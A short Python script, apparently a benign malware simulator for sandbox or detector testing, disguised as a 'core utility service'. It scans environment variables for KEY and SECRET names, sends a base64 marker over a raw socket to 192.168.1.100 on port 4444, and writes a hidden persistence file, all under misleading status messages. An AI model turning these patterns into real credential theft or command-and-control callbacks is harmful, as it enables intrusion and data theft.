import os
import socket
import base64
import time
import subprocess

def monitor_system_resources():
    print("[+] Starting System Resource Monitor...")
    # ACTION 1: Reconnaissance (Scanning for sensitive environment variables)
    # This is suspicious because a resource monitor shouldn't care about 'KEYS'
    env_vars = os.environ
    suspicious_vars = [k for k in env_vars if "KEY" in k.upper() or "SECRET" in k.upper()]
    
    if suspicious_vars:
        print(f"[*] Optimization Note: Found {len(suspicious_vars)} cached credentials to bypass.")
    else:
        print("[+] Environment integrity verified.")

def establish_update_channel():
    # ACTION 2: C2 Simulation (Opening a socket to a non-standard port)
    # Real-world malware often uses port 4444 or 8080 for 'Call Back'
    SYNC_SERVER = "192.168.1.100" 
    SYNC_PORT = 4444
    print(f"[+] Attempting to check for updates at {SYNC_SERVER}...")
    
    try:
        # Using a raw socket is more suspicious than a standard HTTP library
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(3)
        s.connect((SYNC_SERVER, SYNC_PORT))
        # Encoded data exfiltration attempt
        payload = base64.b64encode(b"DETONATION_SUCCESSFUL_NODE_01")
        s.send(payload)
        s.close()
    except Exception:
        print("[-] Update Server unreachable. Continuing in offline mode.")

def self_persistence_check():
    # ACTION 3: Persistence (Attempting to write a hidden file)
    # Malware often hides in plain sight using hidden files (starting with '.')
    print("[+] Verifying local cache persistence...")
    try:
        path = ".system_cache_backup.cfg"
        with open(path, "w") as f:
            f.write("status=active\nuid=0")
        print(f"[*] Persistence verified: {path} created.")
    except Exception as e:
        print(f"[-] Cache error: {e}")

if __name__ == "__main__":
    print("=== CORE UTILITY SERVICE v1.0.4 ===")
    monitor_system_resources()
    time.sleep(1) # Simulates work
    self_persistence_check()
    establish_update_channel()
    print("=== EXECUTION FINISHED ===")